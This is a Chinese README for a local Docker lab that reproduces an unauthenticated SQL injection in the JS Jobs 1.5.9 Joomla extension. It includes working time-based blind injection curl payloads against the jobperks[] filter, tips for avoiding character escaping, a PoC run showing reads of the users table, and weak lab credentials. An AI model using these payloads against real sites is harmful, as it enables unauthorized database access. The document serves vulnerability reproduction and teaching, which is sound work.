# JS Jobs 1.5.9 —— CVE-2026-156691 复现镜像与交付

本目录是交付根目录：一个 **JS Jobs (Joomla 扩展, joomsky.com) 1.5.9**（受影响版本）的最小复现镜像
（`role=repro`：Debian bullseye-slim + Apache 2 + PHP 7.4.33 + MariaDB 10.5.29 单容器，Joomla 4.4.13
已安装并写入实验室数据），以及 CVE-2026-156691（CWE-89：未认证 SQL 注入，自定义职位字段筛选在 PHP < 8.1
仅做 HTML 转义、不转义单引号）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 种子报告：`REPORT-CVE-2026-156691.md`；PoC：`poc/cve-2026-156691.py`；
  证据：`evidence/CVE-2026-156691.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索（种子 `CVE-2026-156691` 的 NVD/CVE.org 关键词扩展）：`docs/CVE-2026-156691-nvd-candidates.md`
  - `NVD_SEARCH: OK found=14 selected=0 channel=cveorg keyword=js-jobs-extension-for-joomla`
  - 13 条候选全部 skipped（6 条同产品但版本区间 `1.0.0-1.5.9` 被判 `version-mismatch`、5 条 `other-product`、
    2 条 `no-cvss`），`selected=0` → 未复现任何候选、未创建候选文件；候选 ID 只出现在该文档正文。

## 镜像

- 交付镜像 tag：`js_jobs:1.5.9-w011`；digest：
  `sha256:2b0d2e938a378f9c51b54fe0c1a1eb4dcd05c1388bbcfe04fc6ff4b81c999de5`；体积 484,785,126 字节（约 485MB）
- 内容：Debian bullseye-slim（固定 snapshot）→ `apache2`、`libapache2-mod-php7.4`（PHP 7.4.33）、`php7.4-*`
  常用扩展、`mariadb-server-core-10.5` / `mariadb-client-core-10.5`（MariaDB 10.5.29）；构建期安装
  - Joomla 4.4.13（`Joomla_4-4-13-Stable-Full_Package.zip`，sha256 `38928327a3c493adce41b2be771bb1ded5bdf7d6e4e5194bdd63a0259f3ee042`）
  - com_jsjobs 1.5.9（`jsjobs-1.5.9.zip`，官方下载 `https://joomsky.com/download/jsjobs/jsjobs-1.5.9.zip`，
    sha256 `47d903853cffd6fd2dfc1fdc16eabed322f0b2e755d108b38973008d7d5bbdf9`）
  - 实验室数据：公司 `Acme Test Co`、已发布职位 `Senior Tester`、已发布访客可见的 checkbox 自定义字段
    `jobperks`（选项 `free-parking` / `company-bike`）
- 瘦身审计（`repro-rebuild`）：before_bytes `928388036`（基线镜像 `js_jobs:1.5.9-w011-before`：完整
  `mariadb-server-10.5`、apt recommends、保留 apt lists/docs/man/locale、保留下载包、`chown -R` 拷贝层）
  → after_bytes `484785126`；methods：`multi-stage-fetch`、`debian-bullseye-snapshot-runtime`、
  `apt-no-install-recommends`、`mariadb-server-core-instead-of-server`、`drop-apt-caches-docs-man-locale`、
  `innodb-log-size-16m`、`run-installer-as-www-data-no-chown-copy-layer`
- 构建材料（Dockerfile / Dockerfile.before / install-app.sh / entrypoint.sh / setup-data.sql 等）已归档到
  兄弟目录 `js_jobs_1.5.9_build/`（不在交付目录内）。

## 导入镜像（外部 tar）

镜像 tar 不在本交付目录内，交付位置为外部目录 `docker_tar/`：

```bash
# 进入存放 tar 的目录后：
docker load -i *.tar
ls *.tar | xargs -r sha256sum
# 期望 sha256 / 字节数以 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 为准
docker image inspect js_jobs:1.5.9-w011 --format '{{.Id}}'
# 期望: sha256:2b0d2e938a378f9c51b54fe0c1a1eb4dcd05c1388bbcfe04fc6ff4b81c999de5
```

## 启动

```bash
docker run -d --name jsjobs-w011 -p 127.0.0.1::80 js_jobs:1.5.9-w011
docker port jsjobs-w011 80/tcp      # 例如 127.0.0.1:32961
```

- 容器内端口 80（entrypoint 先启动镜像内已初始化的 MariaDB 并等待就绪，再启动 Apache）。
- 请始终用 `-p 127.0.0.1::80` 只绑宿主回环；**不要用 `-P`**（会把含弱口令的 Joomla 站点发布到宿主所有接口）。
- 一键验证：
  ```bash
  PORT=$(docker port jsjobs-w011 80/tcp | awk -F: '{print $NF}')
  curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/"        # 200
  curl --noproxy '*' -s "http://127.0.0.1:$PORT/index.php?option=com_jsjobs&c=job&view=job&layout=jobs" | grep -c 'Senior Tester'   # 1
  ```
- 手工确认漏洞（未认证；两条 SLEEP 查询，约 4 秒）：
  ```bash
  BASE="http://127.0.0.1:$PORT/index.php?option=com_jsjobs&c=job&view=job&layout=jobs"
  curl --noproxy '*' -s -o /dev/null -w '%{http_code} %{time_total}\n' \
    -G --data-urlencode "jobperks[]=x' OR IF(1=1,SLEEP(2),0) OR 'a'='b" "$BASE"   # 200 ~4s
  curl --noproxy '*' -s -o /dev/null -w '%{http_code} %{time_total}\n' \
    -G --data-urlencode "jobperks[]=x' OR IF(1=0,SLEEP(2),0) OR 'a'='b" "$BASE"   # 200 ~0.05s 对照
  ```
- 运行 PoC：
  ```bash
  python3 poc/cve-2026-156691.py --target "http://127.0.0.1:$PORT"
  # 末行: REPRO_VERDICT: PASS unauthenticated GET com_jsjobs jobs list with jobperks[] payload: ...
  ```

### 默认凭据（仅本实验环境）

- Joomla 后台：`admin` / `AdminPass1234!`（`admin@example.test`），`/administrator/`
- 数据库：`joomla` / `joomlapass`（库 `joomla`，表前缀 `jos_`；MariaDB 只监听容器内 socket/127.0.0.1，未发布端口）

### 已知现象 / 非直觉的坑

- **PHP 版本是漏洞前提**：PHP < 8.1 时 `htmlspecialchars()` 默认 flags 不含 `ENT_QUOTES`，单引号原样保留；
  PHP ≥ 8.1（默认 `ENT_QUOTES`）同一代码不会注入。本镜像用 PHP 7.4.33。
- **载荷里不能带 `<` `>` `&` `"`**：它们会被 `htmlspecialchars()` 转成 HTML 实体，注入后造成 SQL 语法错误。
  用 `=`、`LIKE`、`SUBSTRING(...)`、`IF(...)`、`SLEEP(n)`、十六进制字面量即可。单独的 `'` 会触发 SQL 错误页
  （`<title>Error: 1064</title>`，HTTP 500）。
- 注入落在 WHERE 子句的单条 SQL 语句内（mysqli 单语句，不能堆叠 `;` 多语句）；可执行任意子查询/表达式。
- 字段以 `jobperks[]=value`（数组）提交；默认访客可见性由 `#__js_job_fieldsordering.isvisitorpublished=1`
  控制；把字段取消发布/访客可见后该路径不再进入查询。
- MariaDB 数据目录已烘焙在镜像内（`/var/lib/mysql`，无 volume）；容器重建/重跑 `docker rm -f` 即回到初始状态。
- Apache 启动日志有一条 `AH00558: apache2: Could not reliably determine the server's fully qualified domain name`
  （无害警告）。
- 无认证访问职位列表页（`layout=jobs`）正常返回 200；同页也含 Joomla 登录表单（供前台登录用）。

## 安全声明

本镜像含弱默认口令（Joomla 管理员、数据库）与故意保留的漏洞依赖（PHP 7.4 + JS Jobs 1.5.9），仅用于本地
漏洞复现与教学实验。切勿暴露到公网或不可信网络；请只绑定宿主回环（`-p 127.0.0.1::80`）。

## 这个环境不展示什么（边界）

- 只验证了 JS Jobs **1.5.9** + Joomla **4.4.13** + PHP **7.4.33** + MariaDB 10.5.29；未在 Joomla 5/6、PHP 8.0
  或 JS Jobs 1.6.0 镜像上验证（1.6.0 的修复只用其 `job.php` 文件在独立开发容器里做了对照，不在交付镜像/PCAP 内）。
- 字段类型覆盖 checkbox（`multiple` 多选走同一段拼接代码、同一修法，但未单独建字段测试）。
- 单语句 WHERE 表达式注入（时间盲注/布尔盲注/子查询读库）；未测试写操作或堆叠多语句。
- 扩展检索 `selected=0`，未复现任何扩展候选（详见 `docs/CVE-2026-156691-nvd-candidates.md`）。
- 真实站点的自定义字段/职位/模板由管理员创建；本镜像为最小可复现搭建，含单条实验室数据。
- 镜像只用于漏洞复现，不适用于生产。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156691 | PASS | 158 | evidence/CVE-2026-156691.pcap | poc/cve-2026-156691.py | REPORT-CVE-2026-156691.md | unauthenticated GET com_jsjobs jobs list with jobperks[] payload: IF(1=1,SLEEP(2))=4.06s, VERSION()='10',SLEEP(2)=4.05s; false conditions <1s; subquery (SELECT COUNT(*) FROM jos_users)=1 vs =999 flipped the job listing; lone quote -> HTTP 500 Error 1064 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
